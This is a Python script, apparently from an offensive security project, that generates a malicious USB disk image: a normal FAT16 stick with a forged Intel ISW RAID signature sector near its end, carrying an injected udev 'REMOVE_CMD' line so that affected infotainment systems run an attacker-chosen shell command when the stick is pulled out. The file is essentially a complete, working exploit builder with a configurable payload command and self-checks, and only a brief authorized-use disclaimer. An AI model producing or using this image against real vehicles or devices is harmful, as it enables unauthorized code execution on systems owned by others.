#!/usr/bin/env python3
"""Build a USB disk image that carries Intel ISW metadata for the
Tesla-style udev REMOVE_CMD test.

The target's libblkid probes the *whole disk* at

    off = ((size / sector_size) - 2) * sector_size

and only checks that the first 24 bytes are the Intel ISW signature
"Intel Raid ISM Cfg Sig. ".  On affected infotainment builds the
mounterd/blkid import path exposes the following `E:` line as a udev
environment variable, and 50-udev-default.rules runs it on removal:

    ACTION=="remove", ENV{REMOVE_CMD}!="", RUN+="$env{REMOVE_CMD}"

This generator builds a normal MBR + FAT16 "USB stick" whose last sectors are
left unallocated, then writes one 512-byte sector at LBA N-2:

    "Intel Raid ISM Cfg Sig. " + "\n" + "E:REMOVE_CMD=" + <command> + zeros

Usage:
    python scripts/make_isw_image.py out.img \\
        [--size-mib 32] [--fs-size-mib 16] [--label FD21C] \\
        [--command '/bin/sh -c "printf usb-cmd-ok >/run/usb-cmd-marker"']
    python scripts/make_isw_image.py out.img --check

The marker command is only an execution proof.  Use this against systems you
own or are explicitly authorized to test.
"""

import argparse
import hashlib
import struct
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

from make_disk_image import SECTOR_SIZE, build_image  # noqa: E402

# libblkid: #define ISW_SIGNATURE "Intel Raid ISM Cfg Sig. "
# (24 bytes including the trailing space; off = (N - 2) * sector_size)
ISW_SIGNATURE = b"Intel Raid ISM Cfg Sig. "
REMOVE_CMD_KEY = b"E:REMOVE_CMD="
DEFAULT_COMMAND = '/bin/sh -c "printf usb-cmd-ok >/run/usb-cmd-marker"'
DEFAULT_SIZE_MIB = 32
DEFAULT_FS_SIZE_MIB = 16
MIN_IMAGE_BYTES = 0x10000          # libblkid isw minsz = 64 KiB
MIN_FS_SIZE_MIB = 16               # FAT16 needs >= 16 MiB for this builder
MBR_PART_TABLE_OFFSET = 446
MBR_PART_ENTRY_SIZE = 16


def _validate_command(command: str) -> bytes:
    if not command:
        raise ValueError("command 不能为空")
    if "\x00" in command or "\n" in command or "\r" in command:
        raise ValueError("command 不能包含 NUL/换行")
    encoded = command.encode("ascii")
    used = len(ISW_SIGNATURE) + 1 + len(REMOVE_CMD_KEY) + len(encoded)
    if used > SECTOR_SIZE:
        raise ValueError(f"command 太长：{used} > {SECTOR_SIZE} 字节")
    return encoded


def _partition_end_lba(image: bytes) -> int | None:
    """End LBA of the first MBR partition, or None when there is no MBR."""

    if len(image) < 512 or image[510:512] != b"\x55\xAA":
        return None
    entry = image[MBR_PART_TABLE_OFFSET:MBR_PART_TABLE_OFFSET + MBR_PART_ENTRY_SIZE]
    if entry[4] == 0:                  # unused partition slot
        return None
    start = struct.unpack_from("<I", entry, 8)[0]
    count = struct.unpack_from("<I", entry, 12)[0]
    return start + count - 1


def build_isw_image(size_mib: int = DEFAULT_SIZE_MIB,
                    command: str = DEFAULT_COMMAND,
                    fs_size_mib: int = DEFAULT_FS_SIZE_MIB,
                    label: str = "FD21C") -> tuple[bytes, dict]:
    """Return (image_bytes, info) for the malicious USB stick."""

    command_bytes = _validate_command(command)
    if size_mib < MIN_FS_SIZE_MIB + 2:
        raise ValueError(f"--size-mib 至少 {MIN_FS_SIZE_MIB + 2}")
    if fs_size_mib < MIN_FS_SIZE_MIB:
        raise ValueError(f"--fs-size-mib 至少 {MIN_FS_SIZE_MIB}")
    if fs_size_mib >= size_mib:
        raise ValueError("--fs-size-mib 必须小于 --size-mib，末尾要留未分配空间")

    # Normal MBR + FAT16 partition, exactly like make_disk_image.py.
    volume, geometry, _ = build_image(fs_size_mib, label, "fat16", True)
    total_sectors = size_mib * 1024 * 1024 // SECTOR_SIZE
    if total_sectors * SECTOR_SIZE < MIN_IMAGE_BYTES:
        raise ValueError("镜像小于 libblkid 的 ISW 最小尺寸")

    image = bytearray(total_sectors * SECTOR_SIZE)
    image[0:len(volume)] = volume

    signature_lba = total_sectors - 2
    sector = bytearray(ISW_SIGNATURE + b"\n" + REMOVE_CMD_KEY + command_bytes)
    sector = sector.ljust(SECTOR_SIZE, b"\x00")
    offset = signature_lba * SECTOR_SIZE
    image[offset:offset + SECTOR_SIZE] = sector

    data = bytes(image)
    info = verify_isw_image(data)
    info.update({
        "size_mib": size_mib,
        "fs_size_mib": fs_size_mib,
        "label": label,
        "command": command,
        "sha256": hashlib.sha256(data).hexdigest(),
        "signature_sha256": hashlib.sha256(sector).hexdigest(),
    })
    return data, info


def verify_isw_image(source) -> dict:
    """Validate the ISW sector and the unallocated tail; return an info dict."""

    if isinstance(source, (bytes, bytearray)):
        data = bytes(source)
    else:
        data = Path(source).read_bytes()

    if len(data) < MIN_IMAGE_BYTES:
        raise ValueError(f"镜像 {len(data)} 字节，小于 ISW 最小尺寸 {MIN_IMAGE_BYTES}")
    if len(data) % SECTOR_SIZE:
        raise ValueError("镜像不是 512 字节扇区的整数倍")

    total_sectors = len(data) // SECTOR_SIZE
    signature_lba = total_sectors - 2
    offset = signature_lba * SECTOR_SIZE

    if data[offset:offset + len(ISW_SIGNATURE)] != ISW_SIGNATURE:
        raise ValueError(f"LBA {signature_lba} 缺少 Intel ISW 签名")
    if data[offset + len(ISW_SIGNATURE)] != 0x0A:
        raise ValueError(f"LBA {signature_lba} 签名后不是换行")

    line_start = offset + len(ISW_SIGNATURE) + 1
    if not data[line_start:line_start + len(REMOVE_CMD_KEY)] == REMOVE_CMD_KEY:
        raise ValueError(f"LBA {signature_lba} 缺少 {REMOVE_CMD_KEY!r}")

    command_start = line_start + len(REMOVE_CMD_KEY)
    command_end = data.find(b"\x00", command_start, offset + SECTOR_SIZE)
    if command_end < 0:
        command_end = offset + SECTOR_SIZE
    command = data[command_start:command_end].decode("ascii", "strict")
    if not command:
        raise ValueError("REMOVE_CMD 为空")

    partition_end = _partition_end_lba(data)
    if partition_end is not None and partition_end >= signature_lba:
        raise ValueError(
            f"分区结束 LBA {partition_end} 覆盖了 ISW 扇区 {signature_lba}；末尾需要未分配空间")

    sector = data[offset:offset + SECTOR_SIZE]
    return {
        "total_sectors": total_sectors,
        "signature_lba": signature_lba,
        "partition_end_lba": partition_end,
        "command": command,
        "signature_sha256": hashlib.sha256(sector).hexdigest(),
    }


def main(argv=None):
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("image", type=Path)
    parser.add_argument("--size-mib", type=int, default=DEFAULT_SIZE_MIB)
    parser.add_argument("--fs-size-mib", type=int, default=DEFAULT_FS_SIZE_MIB)
    parser.add_argument("--label", default="FD21C")
    parser.add_argument("--command", default=DEFAULT_COMMAND)
    parser.add_argument("--check", action="store_true", help="只校验已有镜像")
    args = parser.parse_args(argv)

    if args.check:
        info = verify_isw_image(args.image)
        print(f"image: {args.image} ({info['total_sectors']} sectors)")
        print(f"ISW signature LBA: {info['signature_lba']}")
        print(f"partition end LBA: {info['partition_end_lba']}")
        print(f"REMOVE_CMD: {info['command']}")
        print(f"signature SHA-256: {info['signature_sha256']}")
        print("SELF-CHECK OK")
        return 0

    data, info = build_isw_image(args.size_mib, args.command,
                                 args.fs_size_mib, args.label)
    args.image.parent.mkdir(parents=True, exist_ok=True)
    args.image.write_bytes(data)

    # Read back the exact bytes from disk and verify again.
    checked = verify_isw_image(args.image)
    if checked["signature_sha256"] != info["signature_sha256"]:
        raise SystemExit("readback mismatch")

    print(f"image: {args.image} ({info['size_mib']} MiB, "
          f"{info['total_sectors']} sectors)")
    print(f"ISW signature LBA: {info['signature_lba']} "
          f"(partition ends at {info['partition_end_lba']})")
    print(f"REMOVE_CMD: {info['command']}")
    print(f"sha256: {info['sha256']}")
    print("SELF-CHECK OK")
    return 0


if __name__ == "__main__":
    sys.exit(main())
